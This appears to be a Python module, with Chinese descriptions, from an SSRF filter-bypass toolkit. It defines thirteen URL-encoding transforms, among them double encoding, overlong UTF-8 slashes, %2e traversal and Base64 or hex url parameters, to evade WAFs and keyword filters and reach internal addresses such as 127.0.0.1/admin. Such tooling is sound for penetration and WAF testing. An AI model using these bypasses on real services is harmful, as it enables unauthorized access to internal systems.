"""Category D: encoding and character-level transforms."""

from __future__ import annotations

import base64
from urllib.parse import quote

from ..url_utils import parse_url
from .base import Transform


def _hex_char(char: str, *, upper: bool = True) -> str:
    template = "%{:02X}" if upper else "%{:02x}"
    return "".join(template.format(byte) for byte in char.encode("utf-8"))


def _replace_path(target: str, new_path: str) -> str:
    parsed = parse_url(target)
    if not parsed.has_authority or not parsed.host:
        return target
    return parsed.render(rest=new_path + parsed.tail)


def _encode_first_char_per_segment(path: str, *, unicode_escape: bool = False) -> str:
    if not path:
        return path
    leading = "/" if path.startswith("/") else ""
    body = path[1:] if leading else path
    segments = body.split("/")
    encoded: list[str] = []
    for segment in segments:
        if not segment:
            encoded.append(segment)
            continue
        first = segment[0]
        rest = segment[1:]
        if unicode_escape:
            marker = f"%u{ord(first):04x}" if ord(first) <= 0xFFFF else f"%u{ord(first):08x}"
        else:
            marker = _hex_char(first, upper=True)
        encoded.append(marker + rest)
    return leading + "/".join(encoded)


class SingleURLEncode(Transform):
    id = "single_url_encode"
    name = "单次 URL 编码"
    category = "encoding"
    description = "对完整目标做一次百分号编码，得到可放入查询参数值的字符串。"
    applicable_when = [
        "scheme_whitelist_http",
        "scheme_blacklist_gopher",
        "keyword_filter",
        "slash_filtered",
        "single_decode_only",
        "regex_waf",
        "json_body_only",
        "form_body_only",
    ]
    output_protocols = ["obfuscated"]
    risk_note = "多数 Web 框架只解码一次；编码后的字符串需要被服务端放入参数后再解码才可能还原成 URL。"
    example = "http%3A%2F%2F127.0.0.1%2F"

    def apply(self, target: str) -> str:
        return quote(target, safe="")


class DoubleURLEncode(Transform):
    id = "double_url_encode"
    name = "双次 URL 编码"
    category = "encoding"
    description = "连续做两次百分号编码，使第一次解码后仍保留一层编码。"
    applicable_when = ["double_decode", "scheme_whitelist_http", "regex_waf", "json_body_only", "form_body_only"]
    output_protocols = ["obfuscated"]
    risk_note = "仅对会执行两次解码（例如框架自动解码 + 应用显式解码）的组件有意义。"
    blocked_by = ["single_decode_only"]
    example = "http%253A%252F%252F127.0.0.1%252F"

    def apply(self, target: str) -> str:
        return quote(quote(target, safe=""), safe="")


class PartialPathEncode(Transform):
    id = "partial_path_encode"
    name = "部分路径编码"
    category = "encoding"
    description = "仅编码路径中每段的首字符，例如 /admin 变为 /%61dmin，保持其余部分可读。"
    applicable_when = [
        "keyword_filter",
        "single_decode_only",
        "scheme_whitelist_http",
        "regex_waf",
    ]
    output_protocols = ["obfuscated"]
    risk_note = "改变的是路径编码而非主机；需要目标在路由匹配前完成解码。"
    example = "http://127.0.0.1/%61dmin"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        return _replace_path(target, _encode_first_char_per_segment(parsed.path))


class FullPathEncode(Transform):
    id = "full_path_encode"
    name = "全路径编码"
    category = "encoding"
    description = "把路径中的每个非斜杠字符都百分号编码，路径分隔符 / 保持不变。"
    applicable_when = [
        "keyword_filter",
        "scheme_whitelist_http",
        "regex_waf",
        "json_body_only",
        "form_body_only",
    ]
    output_protocols = ["obfuscated"]
    risk_note = "主机部分仍为明文；若目标是绕过完整 URL 关键字规则，通常需要再叠加主机层变体。"
    example = "http://127.0.0.1/%61%64%6D%69%6E"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        encoded = "".join("/" if char == "/" else _hex_char(char, upper=True) for char in parsed.path)
        return _replace_path(target, encoded or parsed.path)


class UnicodePathEncode(Transform):
    id = "unicode_path_encode"
    name = "Unicode %u 编码"
    category = "encoding"
    description = "把路径每段首字符写为 %uXXXX 形式，例如 a 变为 %u0061。"
    applicable_when = ["keyword_filter", "json_body_only", "form_body_only", "regex_waf"]
    output_protocols = ["obfuscated"]
    risk_note = "%uXXXX 是旧式非标准编码，现代解码器通常不支持；仅用于探测旧解析器或自定义解码逻辑。"
    example = "http://127.0.0.1/%u0061dmin"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        return _replace_path(target, _encode_first_char_per_segment(parsed.path, unicode_escape=True))


class UTF8OverlongSlash(Transform):
    id = "utf8_overlong_slash"
    name = "UTF-8 超长斜杠编码"
    category = "encoding"
    description = "用历史悠久的超长 UTF-8 斜杠序列 %c0%af 替换路径开头的 /。"
    applicable_when = ["keyword_filter", "scheme_whitelist_http", "regex_waf"]
    output_protocols = ["obfuscated"]
    risk_note = "现代 UTF-8 解码器会拒绝超长编码；只有旧版解码实现才可能把它还原为斜杠。"
    example = "http://127.0.0.1%c0%afadmin"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host or not parsed.path.startswith("/"):
            return target
        new_path = "%c0%af" + parsed.path[1:]
        return parsed.render(rest=new_path + parsed.tail)


class PercentCaseMixed(Transform):
    id = "percent_case_mixed"
    name = "百分号大小写混合编码"
    category = "encoding"
    description = "把路径逐字符编码，并交替使用小写与大写十六进制，例如 %2f 与 %6D。"
    applicable_when = [
        "keyword_filter",
        "case_sensitive",
        "regex_waf",
        "json_body_only",
        "form_body_only",
        "slash_filtered",
    ]
    output_protocols = ["obfuscated"]
    risk_note = "百分号十六进制大小写本应等价；仅大小写敏感的正则过滤会受影响。"
    example = "http://127.0.0.1%2f%61%64%6D%69%6E"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        parts: list[str] = []
        for index, char in enumerate(parsed.path):
            parts.append(_hex_char(char, upper=(index % 2 == 1)))
        new_path = "".join(parts)
        return parsed.render(rest=new_path + parsed.tail)


class DotEncodedTraversal(Transform):
    id = "dot_encoded_traversal"
    name = "点编码路径穿越"
    category = "encoding"
    description = "路径含点时把点编码为 %2e；否则在路径前插入 /%2e%2e 段。"
    applicable_when = ["keyword_filter", "dot_filtered", "single_decode_only", "regex_waf"]
    output_protocols = ["obfuscated"]
    risk_note = "部分路由器/反向代理在归一化前解码 %2e，可能形成路径穿越；是否到达目标路径取决于解码顺序。"
    example = "http://127.0.0.1/%2e%2e/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        path = parsed.path
        if "." in path:
            new_path = path.replace(".", "%2e")
        elif path in ("", "/"):
            new_path = "/%2e%2e/"
        elif path.startswith("/"):
            new_path = "/%2e%2e" + path
        else:
            new_path = "/%2e%2e/" + path
        return parsed.render(rest=new_path + parsed.tail)


class SlashEncoded(Transform):
    id = "slash_encoded"
    name = "斜杠编码"
    category = "encoding"
    description = "把路径的第一个 / 编码为 %2f，例如 /admin 变为 %2fadmin。"
    applicable_when = ["slash_filtered", "keyword_filter", "single_decode_only", "regex_waf"]
    output_protocols = ["obfuscated"]
    risk_note = "协议中的 // 与后续路径斜杠仍可能是明文；只有先解码路径再路由的组件会把它视为分隔符。"
    example = "http://127.0.0.1%2fadmin"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        path = parsed.path
        new_path = "%2f" + (path[1:] if path.startswith("/") else path)
        return parsed.render(rest=new_path + parsed.tail)


class QueryValueEncoded(Transform):
    id = "query_value_encoded"
    name = "查询值编码"
    category = "encoding"
    description = "只对现有查询串中每个参数的值做百分号编码，保留参数名与 & 分隔符。"
    applicable_when = ["single_decode_only", "keyword_filter", "regex_waf"]
    output_protocols = ["obfuscated"]
    risk_note = "目标必须已有查询串；若参数值原本已包含百分号，会被二次编码。"
    blocked_by = ["question_filtered", "json_body_only", "form_body_only"]
    example = "http://example.com/fetch?url=http%3A%2F%2F127.0.0.1%2F"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host or "?" not in parsed.rest:
            return target
        before_fragment, hash_mark, fragment = parsed.rest.partition("#")
        path, question_mark, query = before_fragment.partition("?")
        if not question_mark:
            return target
        pairs: list[str] = []
        for pair in query.split("&"):
            name, equals, value = pair.partition("=")
            if equals:
                pairs.append(f"{name}={quote(value, safe='')}")
            else:
                pairs.append(pair)
        new_rest = f"{path}?{'&'.join(pairs)}"
        if hash_mark:
            new_rest += f"#{fragment}"
        return parsed.render(rest=new_rest)


class Base64Param(Transform):
    id = "base64_param"
    name = "Base64 参数编码"
    category = "encoding"
    description = "把完整目标做标准 Base64 编码，并包装为 ?url=... 形式。"
    applicable_when = ["keyword_filter", "single_decode_only", "regex_waf"]
    output_protocols = ["obfuscated"]
    risk_note = "只有当应用显式对 url 参数做 Base64 解码时才会还原目标；标准 Base64 不是 URL 安全编码，复制时需保留 = 填充。"
    blocked_by = ["question_filtered", "json_body_only", "form_body_only"]
    example = "?url=aHR0cDovLzEyNy4wLjAuMS8="

    def apply(self, target: str) -> str:
        token = base64.b64encode(target.encode("utf-8")).decode("ascii")
        return f"?url={token}"


class HexParam(Transform):
    id = "hex_param"
    name = "十六进制参数编码"
    category = "encoding"
    description = "把完整目标按 UTF-8 字节编码为十六进制，并包装为 ?url=0x... 形式。"
    applicable_when = ["keyword_filter", "single_decode_only", "regex_waf"]
    output_protocols = ["obfuscated"]
    risk_note = "只有应用显式按十六进制解码参数值时才能还原；不是通用 URL 编码。"
    blocked_by = ["question_filtered", "json_body_only", "form_body_only"]
    example = "?url=0x687474703a2f2f3132372e302e302e312f"

    def apply(self, target: str) -> str:
        return f"?url=0x{target.encode('utf-8').hex()}"


class ColonEncoded(Transform):
    id = "colon_encoded"
    name = "冒号编码"
    category = "encoding"
    description = "把 authority 中的冒号编码为 %3a，主要用于隐藏端口分隔符或 IPv6 字面量中的冒号。"
    applicable_when = ["colon_filtered", "keyword_filter"]
    output_protocols = ["obfuscated"]
    risk_note = "协议后的冒号仍未编码；要求解析器先解码 authority 再拆分主机与端口。"
    example = "http://127.0.0.1%3a8080/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host or ":" not in parsed.authority:
            return target
        return parsed.render(authority=parsed.authority.replace(":", "%3a"))


TRANSFORMS = [
    SingleURLEncode,
    DoubleURLEncode,
    PartialPathEncode,
    FullPathEncode,
    UnicodePathEncode,
    UTF8OverlongSlash,
    PercentCaseMixed,
    DotEncodedTraversal,
    SlashEncoded,
    QueryValueEncoded,
    Base64Param,
    HexParam,
    ColonEncoded,
]
